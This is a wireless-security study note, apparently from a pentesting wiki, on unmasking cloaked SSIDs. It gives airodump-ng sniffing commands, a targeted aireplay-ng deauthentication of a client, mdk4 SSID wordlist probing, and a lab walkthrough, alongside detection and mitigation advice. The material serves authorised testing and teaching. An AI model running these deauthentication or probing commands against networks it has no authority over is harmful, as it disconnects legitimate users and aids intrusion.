# Hidden SSID and Network Cloaking

SSID cloaking hides a network's name by omitting it from beacon frames, but the name still leaks in probe and association exchanges, so it is weak obscurity that a single deauthentication easily unmasks.

## Overview

"Network cloaking" configures an access point to send beacon frames with an empty or zero-length SSID field, so the network name does not appear in a device's default Wi-Fi list. The theory is that attackers cannot target what they cannot see. In reality the SSID must still be spoken aloud during normal operation — clients name the network when they probe for it and again when they associate — so any monitor-mode listener recovers it, often within seconds and always the moment a client (re)joins. Cloaking is a mild obscurity measure, not a security control, and it can even *degrade* client privacy by making devices actively broadcast the network name.

- Hides the SSID from beacons only, not from client traffic
- Revealed passively by waiting, or actively by forcing a re-association
- Complements the recon-focused note [Hidden-SSID-Discovery](../Wireless-Reconnaissance-and-Traffic-Analysis/Hidden-SSID-Discovery.md)

---

## Theory

A Wi-Fi network is identified by its SSID. Beacons normally advertise it, but a cloaked AP zeroes that field. The SSID nevertheless appears in several other frame types that cloaking does not touch:

- **Probe requests** — a client looking for a saved cloaked network sends directed probe requests containing the SSID.
- **Probe responses** — the AP replies to a matching probe with the SSID present.
- **Association / reassociation requests** — when a client joins, it includes the SSID in the association request.

So the SSID is only "hidden" in the one frame type (the beacon) that broadcasts continuously; it is exposed in the frames that carry actual join activity. An attacker either waits passively for a client to reconnect, or actively **deauthenticates** an existing client to force an immediate reconnection — instantly surfacing the name. Cloaking also harms clients: to find a hidden network they must transmit its name everywhere they go, aiding tracking and Evil-Twin attacks.

> **Note:** Hiding the SSID does not remove it from the air. It just moves it from the beacon into the probe and association frames.

---

## How It Works

1. Sniff the target channel; cloaked networks show as `<length: 0>` or `<hidden>` in airodump-ng with a known BSSID but no name.
2. Identify a connected client (the `STATION` under that BSSID).
3. Send a deauthentication to that client so it drops and immediately reconnects.
4. During reconnection the client's probe/association frames carry the SSID in cleartext.
5. airodump-ng captures and displays the now-revealed ESSID.

---

## Commands

Enable monitor mode and locate the cloaked network:

```bash
airmon-ng start wlan0
airodump-ng wlan0mon
```

A cloaked AP appears with its BSSID but a hidden name:

```text
BSSID              CH  ENC   ESSID
AA:BB:CC:11:22:33   6  WPA2  <length:  0>
```

Lock onto it and its channel to watch for the reveal:

```bash
airodump-ng --channel 6 --bssid AA:BB:CC:11:22:33 wlan0mon
```

Force a connected client to re-associate with a targeted deauthentication:

```bash
aireplay-ng -0 5 -a AA:BB:CC:11:22:33 -c <CLIENT_MAC> wlan0mon
```

| Flag | Meaning |
|---|---|
| `-0 5` | Deauth attack, send 5 bursts |
| `-a` | Target AP BSSID |
| `-c` | Specific client to deauth (forces its re-association) |

When the client reconnects, airodump-ng replaces `<length: 0>` with the real ESSID. Tools like `mdk3`/`mdk4` can also brute-probe common names against a cloaked AP if no client is present:

```bash
mdk4 wlan0mon p -t AA:BB:CC:11:22:33 -f /usr/share/wordlists/ssids.txt
```

---

## Example / Lab Walkthrough

Cloaked WPA2 network at `AA:BB:CC:11:22:33`, channel 6, with one connected client `5E:99:CF:4B:85:5C`.

```bash
airmon-ng start wlan0
airodump-ng --channel 6 --bssid AA:BB:CC:11:22:33 wlan0mon
```

```text
BSSID              CH  ENC   ESSID          STATION
AA:BB:CC:11:22:33   6  WPA2  <length:  0>
AA:BB:CC:11:22:33                            5E:99:CF:4B:85:5C
```

In a second terminal, nudge the client off so it reconnects:

```bash
aireplay-ng -0 5 -a AA:BB:CC:11:22:33 -c 5E:99:CF:4B:85:5C wlan0mon
```

Within seconds airodump-ng resolves the name:

```text
BSSID              CH  ENC   ESSID
AA:BB:CC:11:22:33   6  WPA2  CorpHidden
```

The SSID `CorpHidden` is revealed; cloaking added no real protection.

---

## Best Practices

- Keep airodump-ng locked to the AP's exact channel so the brief probe/association reveal is not missed.
- Prefer passively waiting first — a single reconnection is enough and is quieter than deauth.
- Use a **minimal** deauth burst (`-0 5`) rather than a continuous flood; you only need one reconnection.
- If no client is connected, fall back to an SSID wordlist probe (`mdk4 p`) or wait for a client to appear.

---

## Security Considerations

- SSID cloaking is **obscurity, not security** — report it as such and do not credit it as a control.
- Cloaking can *reduce* client privacy: devices constantly broadcast the hidden name in probes, aiding tracking and Evil-Twin targeting.
- The real protections remain strong encryption (WPA2-AES / WPA3), a strong passphrase, and 802.11w PMF (which also blunts the deauth used here).
- Deauthentication disrupts a legitimate user — noisy and detectable. Authorised testing only.

**Blue-team detection:** A WIDS/WIPS flags the burst of deauthentication frames used to force the reveal, and repeated directed probe requests for a single hidden ESSID stand out in monitor-mode captures. Alert on unexplained deauth floods and on clients probing for cloaked networks.

> **Warning:** Only enumerate or unmask a hidden SSID on networks you are explicitly authorised to test. Forcing a re-association disconnects real users and generates logged, attributable management-frame activity.

---

## Troubleshooting

| Symptom | Likely cause | Fix |
|---|---|---|
| ESSID stays `<length: 0>` | No client (re)associated | Deauth a client, or wait for one to join |
| Deauth has no effect | 802.11w PMF enabled | Passively wait for a natural reconnection |
| Reveal missed | Wrong/hopping channel | Lock airodump-ng to the AP's channel |
| No clients to deauth | Idle network | Use `mdk4 p` SSID wordlist probing |

---

## References

- Aircrack-ng airodump-ng: https://www.aircrack-ng.org/doku.php?id=airodump-ng
- Aircrack-ng aireplay-ng (deauth): https://www.aircrack-ng.org/doku.php?id=deauthentication
- mdk4: https://github.com/aircrack-ng/mdk4

---

## Related
- [Hidden-SSID-Discovery](../Wireless-Reconnaissance-and-Traffic-Analysis/Hidden-SSID-Discovery.md) — recon note on revealing hidden SSIDs
- [Wireless-Security-Measures-and-Bypass](Wireless-Security-Measures-and-Bypass.md) — overview of Wi-Fi "security" measures
- [MAC-Address-Filtering-and-Spoofing](MAC-Address-Filtering-and-Spoofing.md) — companion obscurity-control bypass
- [Deauthentication-Attacks](../Wireless-Denial-of-Service-Attacks/Deauthentication-Attacks.md) — forces the re-association that leaks the SSID
- [Caffe-Latte-Attack](../Caffe-Latte-Attack/Caffe-Latte-Attack.md) — exploits clients probing for saved networks
- [WiFi-Encryption-Protocols](../Wireless-Encryption-and-Authentication/WiFi-Encryption-Protocols.md) — the encryption controls that actually protect
